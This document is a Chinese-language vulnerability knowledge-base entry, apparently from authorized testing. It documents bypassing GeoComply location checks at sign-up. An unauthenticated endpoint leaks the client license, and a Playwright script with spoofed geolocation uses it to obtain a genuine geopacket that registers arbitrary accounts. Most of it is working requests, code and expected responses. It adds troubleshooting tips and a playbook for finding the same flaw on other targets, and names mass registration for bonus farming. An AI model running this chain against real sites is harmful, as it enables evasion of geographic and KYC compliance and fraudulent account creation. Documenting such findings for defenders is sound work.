# GeoComply license 未授权泄露 → 自造真实 geopacket 绕过注册位置校验

关联条目：同目标同接口的"前端硬编码测试用户名名单"绕过（kb id 895）。两条根因不同：
- id 895：服务端信任前端测试名单，**不需要**任何位置凭证；
- 本条目：license 接口缺鉴权，攻击者可拿到**真实**位置凭证，对任何用户名通用。

## 适用面 / 前置条件
- 无需账号、会话、Cookie、Token。
- 需要能访问目标站点，且出口 IP 位于目标允许的司法辖区（本例为美国；GeoComply 的 packet 与出口 IP 国别强相关，出口不对会得到 4017）。
- 需要 Python + Playwright + Chromium（或任何能跑官方 HTML5 SDK 的真实浏览器上下文）。不能用 curl 直接拼包——包由 SDK 与服务端多轮交互生成。

## Step 0：确认门禁存在（基线）
```
POST /api/auth/sign-up HTTP/2
Host: <target>
Content-Type: application/json

{"username":"probe<ts>","password":"<满足复杂度>","email":"probe<ts>@example.com"}
```
预期 → `HTTP 400 {"errors":{"statusCode":400,"error":"GeoComplyPacketRequired","code":4016}}`

随手塞个垃圾包，确认不是"随便什么头都过"：
```
x-geo-packet: eyJ0ZXN0IjoxfQ==
```
预期 → `HTTP 403 {"error":"GeoComplyLocationFailed","code":4017}`

## Step 1：未授权取 GeoComply 客户端 license
```
GET /api/geocomply/license HTTP/1.1
Host: <target>
```
实测 → `HTTP 200`
```json
{"data":{"license":"eyJleHBpcmVzIjoxNzk0MDMzMDUwLCJha2V5IjoiPDRrZXk+Iiwi...<REDACTED 完整 license>"}}
```
license 是 base64(JSON)，解码后含以下字段（值已脱敏，复现时以接口实时返回为准）：
```json
{
  "expires": <unix ts>,
  "akey": "<REDACTED 厂商产品 key>",
  "host": {"url": "https://<region>-es.geocomply.com/configuration"},
  "auth": "<REDACTED 授权票据>",
  ... 可能还含 customerId / policy 等
}
```
该接口不需要任何身份，直接把"能被 GeoComply 服务端认可的客户端身份"发给了匿名访问者——这是整条链的根因。

## Step 2：用官方 SDK + 伪造 geolocation 换取真实 geopacket
关键点：必须在**真实页面上下文**里跑（同源、有 CSP/CORS 放行），并用伪造坐标喂给 SDK。

```python
# sdk_probe.py（要点版）
import asyncio, hashlib, json, re
from playwright.async_api import async_playwright

TARGET = "https://<target>"
LAT, LON = 32.7767, -96.7970        # 任意"合规司法辖区"内坐标
USER_ID = hashlib.sha256(b"geo-probe-001").hexdigest()

async def main(license_str: str):
    async with async_playwright() as p:
        b = await p.chromium.launch()
        ctx = await b.new_context(
            geolocation={"latitude": LAT, "longitude": LON, "accuracy": 15},
            permissions=["geolocation"],
        )
        page = await ctx.new_page()
        await page.goto(TARGET, wait_until="domcontentloaded")
        await page.wait_for_function("window.GcHtml5 !== undefined", timeout=30000)

        packet = await page.evaluate(
            """async (lic) => {
                const client = window.GcHtml5.createClient();
                client.setLicense(lic);
                client.setUserId(arguments[0] /* placeholder, see below */);
                client.setReasonCode(client.REASON_CODE.LOGIN);
                client.setReason('SessionStart');
                return await new Promise((res, rej) => {
                    client.events.on('success', p => res(p));
                    client.events.on('error',   e => rej(new Error(JSON.stringify(e))));
                    client.request();
                });
            }""",
            license_str,
        )
        print(json.dumps({"packet": packet, "len": len(packet)}))

if __name__ == "__main__":
    asyncio.run(main(open("license.txt").read().strip()))
```
说明：
- `setUserId` 传 sha256 十六进制串即可（SDK 期望非明文标识）。
- SDK 内部网络序（可用于排查卡点）：
  1. `POST https://<region>-es.geocomply.com/configuration?plain=1&detectip=1`（XML `conf_req`，auth 来自 license.auth）
  2. `POST https://risksentry.prod.geocomply.com/risksentry/configuration`
  3. `POST https://<region>-es.geocomply.com/enh-engine.php?s=2&detectip=1`
- 成功事件返回 base64 geopacket（本目标实测 1964 字节）。
- **packet 时效极短**，生成后立刻用于 Step 3。

## Step 3：带包注册任意用户名
```
POST /api/auth/sign-up HTTP/2
Host: <target>
Content-Type: application/json
x-geo-packet: <Step 2 的 base64 packet>

{"username":"arb<ts>","password":"<满足复杂度>","email":"arb<ts>@example.com"}
```
实测 → `HTTP 200`
```json
{"data":{"user":{"userId":13708,"username":"arb<ts>","isEmailVerified":false,
  "userWallet":[{"currencyCode":"GC"},{"currencyCode":"PSC"},{"currencyCode":"RSC"}]}},
 "errors":[]}
```
userId 为真实自增 ID、钱包行同时落库 → 账号是业务库里真实存在的账户，可用于后续登录、领注册类奖励、进入需登录态的接口面。

## 判据速查
| 响应 | 含义 |
|---|---|
| 200 + data.user.userId | 绕过成立，账号真实落库 |
| 400 code=4016 GeoComplyPacketRequired | 没带 x-geo-packet |
| 403 code=4017 GeoComplyLocationFailed | 带了包但 GeoComply 侧不认：packet 过期/重放、出口 IP 国别不符、坐标与 IP 冲突 |
| 400 其它 | 口令复杂度 / 邮箱格式 / 用户名已存在，与位置校验无关 |

## 常见失败原因
- 出口 IP 不在 license 允许的国家 → 4017。license 与 **IP 国别**强绑，光改 geolocation 不够。
- 在 `file://` 或空白页里跑 SDK → CORS/CSP 或域名校验失败；必须在目标站点页面上下文。
- license 已过期（`expires` 很短）→ 重新 GET `/api/geocomply/license`。
- SDK 未就绪就调用 → `window.GcHtml5` 未定义，需 `wait_for_function`。
- 复用上一个 packet 再发一次 → 4017（服务端去重/时效）。

## 同类目标排查手法
1. 注册/登录处出现 4016/4017 这类业务码 → 说明接了 GeoComply/GeoFence 类厂商。
2. 抓前端对 `/api/geocomply/license`、`/api/geo/*`、`/license` 的请求，去掉 Cookie/Token 重放，看是否匿名 200 —— license 泄露是最常见的通杀点。
3. 拿到 license 后用官方 SDK 按上文跑一遍，伪造到目标允许的辖区坐标。
4. 用返回的 packet 直接打业务接口，配合基线/垃圾包两组对照，证明放行由真实凭证造成。

## 影响面
位置合规校验实质失效（KYC/地域限制可被绕过）；可批量注册真实账号用于套取注册奖励、占位、后续资金面测试。

## 备注
- 所有测试账号为自建，未改动他人数据；属于授权范围（task#55）。
- 本条目不含任何真实口令、完整 license 或密钥原文。
